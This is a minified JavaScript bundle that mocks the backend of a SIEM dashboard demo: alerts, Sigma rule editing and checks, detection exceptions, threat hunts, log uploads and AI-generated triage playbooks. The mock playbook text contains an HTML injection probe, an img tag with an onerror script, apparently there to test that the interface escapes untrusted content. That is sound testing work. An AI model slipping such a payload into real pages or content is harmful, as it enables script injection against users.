r.length>0&&r.every(e=>n.every(t=>za(t,e)))}),a=i.filter(e=>e.status!==`closed`);return{reach:{alerts:r.length,looked:r.length,covered:i.length,open:a.length},open:a}}function Ha(e,t){let n=new Map;for(let r of e)n.set(t(r),[...n.get(t(r))??[],r]);return n}function Ua(e,t){let n=e.alerts.filter(e=>e.ruleType!==`system`&&e.lastSeen>=Q(-t)),r=[...Ha(n,e=>e.ruleId)].filter(([,e])=>e.length>1).map(([t,n])=>{let r=e.rules.find(e=>e.id===t),i=Ia().filter(e=>e.ruleId===t&&e.state===`active`),a=[`host`,`user`,`ip`].flatMap(e=>{let[t]=[...Ha(n.flatMap(t=>t.entities[`${e}s`]),e=>e)].map(([e,t])=>[e,t.length]).sort((e,t)=>t[1]-e[1]);return t&&t[1]*2>n.length?[{what:e,value:t[0],alerts:t[1]}]:[]}),o=n.filter(e=>e.status===`closed`);return{id:t,title:n[0]?.ruleTitle??``,type:n[0]?.ruleType===`correlation`?`correlation`:`sigma`,level:r?.level??null,enabled:r?.enabled??!1,alerts:n.length,matches:n.reduce((e,t)=>e+t.count,0),closed:o.length,harmless:o.filter(e=>e.resolution!==`true_positive`).length,often:a.sort((e,t)=>t.alerts-e.alerts),exceptions:i.length,leftOut:i.reduce((e,t)=>e+t.leftOut,0)}});return r.sort((e,t)=>t.alerts-e.alerts||t.matches-e.matches||(e.id<t.id?-1:1)),{days:t,from:Q(-t),alerts:n.length,rules:r.slice(0,10)}}function Wa(e){let t=t=>e().rules.find(e=>e.id===t)?.title??null,n=e=>({...e,ruleTitle:t(e.ruleId)}),r=e=>{let t=g.safeParse(e);return Ia().find(e=>e.id===t.data?.id)},i=()=>E(404,`Not Found`,`Exception not found`);return[_.get(`/api/exceptions`,({request:e})=>{let t=je.safeParse(O(e));if(!t.success)return D(t.error);let{ruleId:r,state:i}=t.data,a=Ia().filter(e=>e.state===`active`==(i===`active`)).filter(e=>r===void 0||e.ruleId===null||e.ruleId===r).sort((e,t)=>e.until<t.until?-1:1);return v.json({items:a.map(n)})}),_.post(`/api/exceptions/reach`,async({request:t})=>{let n=ae.safeParse(await k(t));return n.success?v.json(Va(e(),n.data.ruleId,n.data.conditions).reach):D(n.error)}),_.post(`/api/exceptions`,async({request:r})=>{let i=Ke.safeParse(await k(r));if(!i.success)return D(i.error);let{ruleId:a,conditions:o,reason:s,days:c,closeOpen:l}=i.data,u=l?Va(e(),a,o).open:[];for(let e of u)e.status=`closed`,e.resolution=`false_positive`,e.note??=s;let d={id:ja(Pa+=1),ruleId:a,ruleTitle:null,conditions:o,reason:s,createdBy:P(),createdAt:Q(0),until:Q(c),state:`active`,endedBy:null,endedAt:null,leftOut:0,lastLeftOut:null};return Ia().push(d),R({actor:P(),action:`exception.create`,target:d.id,details:{rule:t(a),reason:s,until:d.until}}),v.json({exception:n(d),closed:u.length},{status:201})}),_.patch(`/api/exceptions/:id`,async({params:e,request:t})=>{let a=o.safeParse(await k(t));if(!a.success)return D(a.error);let s=r(e);return s?s.state===`ended`?E(409,`Conflict`,`This exception was ended`):(s.reason=a.data.reason??s.reason,a.data.days!==void 0&&(s.until=Q(a.data.days),s.state=`active`),v.json(n(s))):i()}),_.post(`/api/exceptions/:id/end`,({params:e})=>{let t=r(e);return t?(t.state!==`ended`&&(t.state=`ended`,t.endedBy=P(),t.endedAt=Q(0)),v.json(n(t))):i()}),_.get(`/api/noise`,({request:t})=>{let n=re.safeParse(O(t));return n.success?v.json(Ua(e(),n.data.days)):D(n.error)})]}var Ga=new Map;function Ka(e){let t=Ga.get(e),[n]=t??[],r=t?.at(-1);return n===void 0||r===void 0||n.source===null?null:{version:n.version,createdBy:r.writtenBy,createdAt:r.writtenAt,changedBy:n.writtenBy,changedAt:n.writtenAt}}var qa=/^([a-z_-]+):\s*(.*)$/i,Ja=new Set([`title`,`id`,`name`,`related`,`status`,`description`,`references`,`author`,`date`,`modified`,`tags`,`logsource`,`detection`,`correlation`,`falsepositives`,`level`,`license`]),Ya=e=>e.trim().replace(/^(['"])(.*)\1$/,`$2`);function Xa(e){let t={tops:new Map,under:new Map,selections:new Map,condition:null},n=``;for(let[r,i]of e.split(`
`).entries()){let e=r+1;if(/^\s*(#.*)?$/.test(i))continue;let[,a,o=``]=qa.exec(i)??[];a===void 0?t.under.set(n,[...t.under.get(n)??[],{text:i,line:e}]):(n=a,t.tops.set(a,{value:Ya(o),line:e}))}let r=[];for(let{text:e,line:n}of t.under.get(`detection`)??[]){let[,i=``,a=``]=/^\s*([^:]+?):(?:\s+(.*))?$/.exec(e)??[];/^\s*- /.test(e)?r.at(-1)?.values.push(Ya(e.replace(/^\s*- /,``))):i===`condition`?t.condition={text:a,line:n}:/^\s{4}\S/.test(e)?t.selections.set(i,r=[]):r.push({key:i,values:a===``?[]:[Ya(a)]})}return t}var Za=e=>e.split(/[\s()]+/).filter(e=>!/^(and|or|not|of|them|all|\d*)$/i.test(e));function Qa(e,t,n){let r=[],i=(e,t,n={})=>r.push({severity:e,code:t,detail:null,suggestion:null,line:null,...n}),{tops:a,selections:o,condition:s}=e;for(let[e,{line:t}]of a)Ja.has(e)||i(`warning`,`key`,{detail:e,line:t});let c=a.has(`correlation`),l=c?[]:[`logsource`,`detection`];for(let t of[`title`,`id`,...l,`level`]){let n=a.get(t);(n===void 0||n.value===``&&!e.under.has(t))&&i(`error`,`missing`,{detail:t,line:n?.line??null})}let u=a.get(`level`);if(u?.value&&!ge.safeParse(u.value).success){let e=pe.find(e=>e[0]===u.value[0])??null;i(`error`,`level`,{detail:u.value,suggestion:e,line:u.line})}let d=a.get(`id`);if(d?.value){let{value:e,line:r}=d,a=n.find(n=>n.id===e&&n.id!==t);t!==void 0&&e!==t?i(`error`,`id-changed`,{detail:t,line:r}):a&&i(`error`,`id-taken`,{detail:a.title,line:r})}if(!c&&a.has(`detection`)){s===null&&i(`error`,`missing`,{detail:`condition`});for(let e of Za(s?.text??``))e.includes(`*`)||o.has(e)||i(`error`,`condition-name`,{detail:e,line:s?.line??null})}return r.sort((e,t)=>(e.line??1/0)-(t.line??1/0))}function $a(e,{attack:t}){let n=t=>e.tops.get(t)?.value||null,r=t=>(e.under.get(t)??[]).map(({text:e})=>Ya(e.replace(/^\s*- /,``))),i=Object.fromEntries((e.under.get(`logsource`)??[]).map(({text:e})=>e.split(`:`).map(e=>e.trim()))),a=ce(r(`tags`)),o=n(`id`)??``,s=r(`references`).find(e=>e.startsWith(`https://github.com/SigmaHQ/`));return{id:o,name:n(`name`),title:n(`title`)??``,description:n(`description`),type:e.tops.has(`correlation`)?`correlation`:`sigma`,level:ge.catch(`medium`).parse(n(`level`)),status:`experimental`,author:n(`author`),references:r(`references`),date:n(`date`),modified:n(`modified`),tags:r(`tags`),techniques:a,tactics:t.tacticsFor(a),logsource:e.tops.has(`correlation`)?null:i,falsepositives:r(`falsepositives`),origin:`own`,path:`rules/own/${o}.yml`,url:s??null,license:s===void 0?null:`DRL-1.1`,supported:!0,unsupportedReason:null,buildingBlock:!1,enabled:!1}}var eo=(e,t)=>t.logsources.some(t=>[`product`,`category`,`service`].every(n=>e.logsource?.[n]===void 0||e.logsource[n]===t[n]));function to(e,t,n){let r=Xa(t),i=Qa(r,n,e.rules),a=$a(r,e),o=e.events.filter(e=>eo(a,e)).slice(0,50),s=new Set(o.flatMap(({fields:e})=>Object.keys(e))),c=Hr(a)||a.type===`sigma`&&o.length===0,l=(r.under.get(`correlation`)??[]).map(({text:e})=>Ya(e.replace(/^\s*- /,``))),{product:u}=a.logsource??{},d=u===`windows`?`windows_sysmon`:`linux_logs`;return{problems:i,rule:i.some(({severity:e})=>e===`error`)?null:a,logs:a.type===`sigma`?{arrive:!c,feeds:c?[d]:[]}:null,silences:e.rules.filter(e=>l.includes(e.id)||e.name&&l.includes(e.name)).map(({id:e,title:t})=>({id:e,title:t})),fields:[...s].sort()}}function no(e,{key:t,values:n}){let r=e.toLowerCase();return n.some(e=>{let n=e.toLowerCase();return t.includes(`|contains`)?r.includes(n):t.includes(`|startswith`)?r.startsWith(n):t.includes(`|endswith`)?r.endsWith(n):r===n})}function ro(e,t,n){let r=new Map(Object.entries(n.fields).map(([e,t])=>[e.toLowerCase(),String(t)])),i=[...e.selections].map(([t,n])=>{let i=n.map(e=>{let t=r.get((e.key.split(`|`)[0]??``).toLowerCase())??null;return{key:e.key,matched:t!==null&&no(t,e),said:t}}),a=RegExp(`\\bnot\\s+(\\d+ of )?${t}\\b`).test(e.condition?.text??``);return{name:t,matched:i.every(({matched:e})=>e),leavesOut:a,items:i}}),a=!eo(t,n);return{event:n,matched:!a&&i.every(e=>e.matched!==e.leavesOut),otherLogs:a,parts:a?[]:i}}function io(e,t,n){let r=e.events.map(e=>ro(t,n,e)).filter(({otherLogs:e})=>!e),i=r.filter(({matched:e})=>e),a=({parts:e})=>e.flatMap(({items:e})=>e).filter(({matched:e})=>e).length,[o]=r.toSorted((e,t)=>a(t)-a(e)),s=o===void 0?[]:[o];return{hours:168,matched:i.length,times:i.slice(0,5).map(({event:e})=>e.ts),examples:i.length>0?i.slice(0,5):s}}var ao={en:[`Say in a few words what it detects`,`What it looks for and why it matters`],es:[`Di en pocas palabras qué detecta`,`Qué busca y por qué importa`]};function oo(e,t={product:`linux`,service:`sshd`},n=[[`event.outcome`,`failure`]]){let[r,i]=ao[e];return[`# ${r}`,`title: `,`id: ${rt()}`,`status: experimental`,`# ${i}`,`description: `,`author: ${P()}`,`date: ${new Date().toISOString().slice(0,10)}`,`logsource:`,...Object.entries(t).map(([e,t])=>`    ${e}: ${String(t)}`),`detection:`,`    selection:`,...n.map(([e,t])=>`        ${e}: '${String(t).replaceAll(`'`,`''`)}'`),`    condition: selection`,`level: medium`,``].join(`
`)}var so=(e,{id:t,title:n,url:r})=>e.replace(/^title:.*$/m,`title: ${n} (copy)`).replace(/^id:.*$/m,`id: ${rt()}\nrelated:\n    - id: ${t}\n      type: derived`).replace(/^references:$/m,r===null?`references:`:`license: DRL-1.1\nreferences:\n    - ${r}`),co=(e,t)=>E(409,`Conflict`,`The rule was not changed`,t.map(t=>({path:e,message:t})));function lo(e,t,n,r){let i=$a(Xa(t),e),a=Ga.get(i.id)??[],o=e.rules.find(({id:e})=>e===i.id),s={...i,enabled:o?.enabled??!1};e.rules=[...e.rules.filter(({id:e})=>e!==s.id),s].sort(or),e.ruleSources.set(s.id,t);let c=(a[0]?.version??0)+1;return Ga.set(s.id,[{version:c,source:t,writtenBy:n,writtenAt:r},...a]),s}function uo(e,t,{by:n=P(),at:r=new Date().toISOString()}={}){return lo(e,t,n,r)}function fo(t){let n=({id:e,name:n})=>{let r=t();return r.rules.filter(t=>t.origin===`own`&&t.type===`correlation`&&t.id!==e).filter(t=>{let i=r.ruleSources.get(t.id)??``;return i.includes(e)||n!==null&&i.includes(n)}).map(({title:e})=>e)},r=({problems:e})=>e.filter(({severity:e})=>e===`error`).map(({code:e,detail:t})=>({path:`source`,message:`${e} (${t??``})`}));function i(e,n){let r=f.safeParse(e);if(!r.success)return D(r.error);let i=t().rules.find(({id:e})=>e===r.data.id);if(!i)return E(404,`Not Found`,`Rule not found`);let a=Ka(i.id);return a===null?co(`not-own`,[`not one of the dashboard`]):n(i,a)}let a=(e,t)=>R({actor:P(),action:e,target:t.id,details:{title:t.title}});return[_.get(`/api/rules/new`,({request:e})=>{let n=Be.safeParse(O(e));if(!n.success)return D(n.error);let{from:r,event:i,language:a}=n.data,o=t();if(r!==void 0){let e=o.rules.find(({id:e})=>e===r),t=o.ruleSources.get(r);return!e||t===void 0?E(404,`Not Found`,`Rule not found`):v.json({source:so(t,e)})}if(i===void 0)return v.json({source:oo(a)});let s=o.events.find(({id:e})=>e===i);if(!s)return E(404,`Not Found`,`Event not found`);let c=Object.entries(s.fields).filter(([,e])=>e!==null);return v.json({source:oo(a,s.logsources[0],c.slice(0,3))})}),_.post(`/api/rules/check`,async({request:e})=>{let n=He.safeParse(await k(e));return n.success?v.json(to(t(),n.data.source,n.data.id)):D(n.error)}),_.post(`/api/rules/try`,async({request:e})=>{let n=be.safeParse(await k(e));if(!n.success)return D(n.error);let i=t(),{source:a,id:o,with:s}=n.data,c=r(to(i,a,o));if(c.some(({message:e})=>e!==`missing (title)`))return E(400,`Bad Request`,`The rule cannot run`,c);let l=Xa(a),u=$a(l,i);if(s.kind===`recent`)return v.json(io(i,l,u));if(s.kind===`line`)return E(400,`Bad Request`,`The line cannot be read`,[{path:`with.text`,message:`the mock does not read lines`}]);let d=i.events.find(e=>e.id===s.id);if(!d)return E(404,`Not Found`,`Event not found`);let f=ro(l,u,d),p=+!!f.matched;return v.json({hours:null,matched:p,times:[],examples:[f]})}),_.post(`/api/rules`,async({request:e})=>{let n=De.safeParse(await k(e));if(!n.success)return D(n.error);let i=r(to(t(),n.data.source));if(i.length>0)return E(400,`Bad Request`,`The rule cannot run`,i);let o=uo(t(),n.data.source);return a(`rule.create`,o),v.json(o,{status:201})}),_.put(`/api/rules/:id`,async({params:n,request:o})=>{let s=e.safeParse(await k(o));if(!s.success)return D(s.error);let{source:c,version:l}=s.data;return i(n,(e,n)=>{if(n.version!==l)return co(`changed`,[`somebody changed it`]);let i=r(to(t(),c,e.id));if(i.length>0)return E(400,`Bad Request`,`The rule cannot run`,i);if(c===t().ruleSources.get(e.id))return v.json(e);let o=uo(t(),c);return a(`rule.edit`,o),v.json(o)})}),_.delete(`/api/rules/:id`,({params:e})=>i(e,(e,r)=>{let i=n(e);if(i.length>0)return co(`breaks`,i);let o=t();o.rules=o.rules.filter(({id:t})=>t!==e.id),o.ruleSources.delete(e.id);let s=new Date().toISOString(),c={version:r.version+1,source:null,writtenBy:P()};return Ga.set(e.id,[{...c,writtenAt:s},...Ga.get(e.id)??[]]),a(`rule.delete`,e),new v(null,{status:204})})),_.get(`/api/rules/:id/versions`,({params:e})=>i(e,e=>v.json({items:Ga.get(e.id)??[]})))]}var $=new Map;function po(e,t,n,r){let i=new Map(e.events.map(e=>[e.id,e])),a=e.alerts.filter(e=>e.ruleId===t.id),o=a.flatMap(({id:t})=>e.alertEvents.get(t)??[]).flatMap(e=>i.get(e)??[]).filter(({ts:e})=>e>=n.from&&Date.parse(e)<=r).sort((e,t)=>e.ts<t.ts?1:-1),s=new Map,c=it[n.bucket],l=n.utcOffset*6e4;for(let{ts:e}of o){let t=Math.floor((Date.parse(e)+l)/c)*c-l;s.set(t,(s.get(t)??0)+1)}let u=r>=Date.parse(n.to);return{...n,state:u?`done`:`running`,doneTo:new Date(r).toISOString(),events:o.length*3,matches:o.length,alerts:o.length===0?0:a.length,firstMatch:o.at(-1)?.ts??null,lastMatch:o[0]?.ts??null,overTime:[...s].sort(([e],[t])=>e-t).map(([e,t])=>({t:new Date(e).toISOString(),count:t})),found:o.slice(0,50).map(e=>({t:e.ts,silentSince:null,events:1,event:e})),endedAt:u?new Date().toISOString():null}}var mo=({from:e,to:t,utcOffset:n})=>({from:new Date(e).toISOString(),to:new Date(t).toISOString(),state:`running`,doneTo:new Date(e).toISOString(),events:0,matches:0,alerts:0,leftOut:0,firstMatch:null,lastMatch:null,bucket:Date.parse(t)-Date.parse(e)>3*it[`1d`]?`1d`:`1h`,utcOffset:n,overTime:[],found:[],startedBy:P(),startedAt:new Date().toISOString(),endedAt:null});function ho(e){function t(t){let n=f.safeParse(t);return n.success?e().rules.find(({id:e})=>e===n.data.id)??E(404,`Not Found`,`Rule not found`):D(n.error)}let n=e=>({hunt:$.get(e.id)??null}),r=(e,{id:t,title:n})=>R({actor:P(),action:e,target:t,details:{title:n}});return[_.get(`/api/rules/:id/hunt`,({params:r})=>{let i=t(r);if(i instanceof v)return i;let a=$.get(i.id);if(a?.state===`running`){let[t,n,r]=[a.from,a.to,a.doneTo].map(e=>Date.parse(e)),o=Math.min(n??0,(r??0)+((n??0)-(t??0))/4);$.set(i.id,po(e(),i,a,o))}return v.json(n(i))}),_.post(`/api/rules/:id/hunt`,async({params:e,request:i})=>{let a=t(e);if(a instanceof v)return a;let o=Se.safeParse(await k(i));return o.success?a.supported?[...$.values()].some(({state:e})=>e===`running`)?E(409,`Conflict`,`Another hunt is running`):($.set(a.id,mo(o.data)),r(`hunt.start`,a),v.json(n(a),{status:201})):E(409,`Conflict`,`The engine cannot run this rule`):D(o.error)}),_.post(`/api/rules/:id/hunt/stop`,({params:e})=>{let i=t(e);if(i instanceof v)return i;let a=$.get(i.id);return a?.state===`running`&&($.set(i.id,{...a,state:`stopped`,endedAt:new Date().toISOString()}),r(`hunt.stop`,i)),v.json(n(i))})]}var go=`<img src=x onerror="alert(1)"> Check the parent process.`,_o={en:{summary:e=>`The rule "${e}" matched. Confirm whether the activity was expected.`,detects:e=>e,matters:`Unexpected activity of this kind often precedes privilege escalation or persistence.`,triage:[`Review the full event and the fields the rule uses.`,go,`Look for related alerts on the same host within 15 minutes.`],response:[`Confirm with the system owner.`,`Contain the host if the activity is not explained.`],severity:e=>`Level ${e} reflects how specific the rule is.`,noFalsePositives:`Administrative activity.`},es:{summary:e=>`La regla "${e}" coincidió. Confirma si la actividad era esperada.`,detects:()=>`Eventos que coinciden con las condiciones de la regla.`,matters:`Una actividad inesperada de este tipo suele preceder a una escalada de privilegios o a persistencia.`,triage:[`Revisa el evento completo y los campos que usa la regla.`,go,`Busca alertas relacionadas en el mismo host en 15 minutos.`],response:[`Confirma con el responsable del sistema.`,`Contén el equipo si la actividad no tiene explicación.`],severity:e=>`El nivel ${e} refleja lo específica que es la regla.`,noFalsePositives:`Actividad administrativa.`}};function vo(e,t){if(e.origin!==`sigmahq`||e.path===`rules/sigma/linux/builtin/lnx_buffer_overflows.yml`)return null;let n=_o[t];return{ruleId:e.id,lang:t,playbook:{summary:n.summary(e.title),whatItDetects:n.detects(e.description??e.title),whyItMatters:n.matters,triageSteps:[...n.triage],falsePositives:e.falsepositives.length>0?e.falsepositives:[n.noFalsePositives],responseSteps:[...n.response],severityRationale:n.severity(e.level)},rule:{title:e.title,author:e.author,url:e.url,license:e.license},generated:{tool:`content-pack/1`,model:`a-model`,at:`2026-10-26T02:47:30+00:00`,review:`unreviewed`,notice:`AI-generated content. Review it before relying on it.`},ruleChanged:null}}function yo(e,t){let n=performance.now(),r=t.split(`
`),i=e===`linux_auth`?e=>/^\S+\s+\S+\s+\S+[^:]*:/.test(e):e===`sysmon`||e===`windows_event`||e===`journald`||e===`m365_audit`?e=>e.trimStart().startsWith(`{`):e===`syslog`||e===`fortigate`?e=>/^\s*[<{]/.test(e):e===`sysmon_linux`?e=>e.includes(`<Event>`):e=>/^\S+ \S+ \S+ \[[^\]]+\] "/.test(e),a=0,o=0,s=[];return r.forEach((t,n)=>{let r=t.replace(/\r$/,``);r.trim()!==``&&(i(r)?a+=1:(o+=1,s.length<20&&s.push({line:n+1,reason:e===`linux_auth`?`not a syslog line`:`not an access log line`})))}),{accepted:a,rejected:o,rejections:s,alertsCreated:0,alertsUpdated:0,durationMs:Math.round((performance.now()-n)*100)/100,pending:0,late:0}}function bo(e){return[wr,...Mr(),...ka(),...ji(e),...pi(),...fo(e),...ho(e),...Wa(e),...Br(),...ti(),_.get(`/api/health`,()=>v.json({status:`ok`,db:`ok`,version:`0.1.0-mock`})),...Sa(e),_.get(`/api/alerts`,({request:t})=>{let n=h.safeParse(O(t));return n.success?v.json(da(e(),n.data)):D(n.error)}),_.post(`/api/alerts/bulk`,async({request:t})=>{let r=n.safeParse(await k(t));if(!r.success)return D(r.error);let i=new Date().toISOString(),a=0;for(let t of e().alerts)r.data.ids.includes(t.id)&&(t.status=r.data.status,t.resolution=r.data.resolution??null,t.updatedAt=i,a+=1);return v.json({updated:a})}),_.get(`/api/alerts/:id`,({params:t})=>{let n=g.safeParse(t);if(!n.success)return D(n.error);let r=fa(e(),n.data.id);return r?v.json(r):E(404,`Not Found`,`No such alert.`)}),_.patch(`/api/alerts/:id`,async({params:t,request:n})=>{let r=g.safeParse(t);if(!r.success)return D(r.error);let i=Ne.safeParse(await k(n));if(!i.success)return D(i.error);let a=e().alerts.find(e=>e.id===r.data.id);return a?(a.status=i.data.status,a.resolution=i.data.resolution??null,i.data.note!==void 0&&(a.note=i.data.note),a.updatedAt=new Date().toISOString(),v.json(a)):E(404,`Not Found`,`No such alert.`)}),_.get(`/api/rules`,({request:t})=>{let n=me.safeParse(O(t));return n.success?v.json(pa(e(),n.data)):D(n.error)}),_.get(`/api/rules/:id`,({params:t})=>{let n=f.safeParse(t);if(!n.success)return D(n.error);let r=e(),i=r.rules.find(e=>e.id===n.data.id);return i?v.json({rule:i,source:r.ruleSources.get(i.id)??``,waiting:Hr(i),own:Ka(i.id)}):E(404,`Not Found`,`No such rule.`)}),_.get(`/api/rules/:id/playbook`,({params:t,request:n})=>{let r=f.safeParse(t);if(!r.success)return D(r.error);let i=he.safeParse(O(n));if(!i.success)return D(i.error);let a=e().rules.find(e=>e.id===r.data.id);if(!a)return E(404,`Not Found`,`Rule not found`);let o=vo(a,i.data.lang);return o?v.json(o):E(404,`Not Found`,`No playbook for this rule`)}),_.patch(`/api/rules/:id`,async({params:t,request:n})=>{let r=f.safeParse(t);if(!r.success)return D(r.error);let i=fe.safeParse(await k(n));if(!i.success)return D(i.error);let a=e().rules.find(e=>e.id===r.data.id);if(!a)return E(404,`Not Found`,`No such rule.`);let{enabled:o,level:s}=i.data;if(o!==void 0&&(a.enabled=o),s!==void 0){let e=a.authorLevel??a.level;a.level=s??e,a.level===e?delete a.authorLevel:a.authorLevel=e}return v.json(a)}),_.get(`/api/stats/overview`,({request:t})=>{let n=m.safeParse(O(t));return n.success?v.json(ga(e(),n.data)):D(n.error)}),_.get(`/api/attack`,({request:t})=>{let n=ie.safeParse(O(t));return n.success?v.json(_a(e(),n.data)):D(n.error)}),_.get(`/api/coverage`,()=>v.json(Gr)),_.post(`/api/ingest/upload`,async({request:e})=>{let t=r.safeParse(O(e));if(!t.success)return D(t.error);if(!(e.headers.get(`content-type`)??``).startsWith(`text/plain`))return E(415,`Unsupported Media Type`,`Send text/plain.`);let n=await e.text();return new TextEncoder().encode(n).length>5242880?E(413,`Payload Too Large`,`The upload limit is 5 MB.`):v.json(yo(t.data.source,n))})]}var xo;function So(){return xo??=rr(),xo}function Co(e){xo=e}var wo=bo(So);function To(e,{intervalMs:t=45e3,seed:n=7}={}){let r=On(n);return n=>{let i=setTimeout(()=>n.onOpen(),0),a=setInterval(()=>{let t=e(),i=b(r,t.alerts.filter(e=>e.level!==`informational`)),a=Date.now(),o=new Date(a).toISOString(),s={...i,id:An(a,r),status:`new`,resolution:null,note:null,count:1,firstSeen:o,lastSeen:o,createdAt:o,updatedAt:o};t.alerts.unshift(s),t.alertEvents.set(s.id,t.alertEvents.get(i.id)??[]),n.onMessage(`alert.created`,JSON.stringify(s))},t);return{close:()=>{clearTimeout(i),clearInterval(a)}}}}var Eo={today:2400,before:2300},Do=e=>_.get(`${Ve}/rules/:id/playbook`,async({params:t,request:n})=>{let{lang:r}=he.parse(O(n)),i=()=>E(404,`Not Found`,`No playbook for this rule`),a=So().rules.find(({id:e})=>e===t.id);if(!a)return i();let o=await e(`/ambar-siem/playbooks/${a.id}.json`);if(!o.ok)return i();let{playbooks:s,generated:c}=await o.json(),{id:l,title:u,author:d,url:f,license:p}=a,m={ruleId:l,lang:r,playbook:s[r],rule:{title:u,author:d,url:f,license:p},generated:c,ruleChanged:null};return v.json(m)});function Oo(){Co(rr({ordinary:Eo})),vr();let e=window.fetch.bind(window),t=[Do(e),...wo];return window.fetch=async(n,r)=>{let i=new Request(n,r);return new URL(i.url).pathname.startsWith(`/api/`)?await tt(t,i)??new Response(null,{status:404}):e(i)},To(So)}export{Oo as startDemo};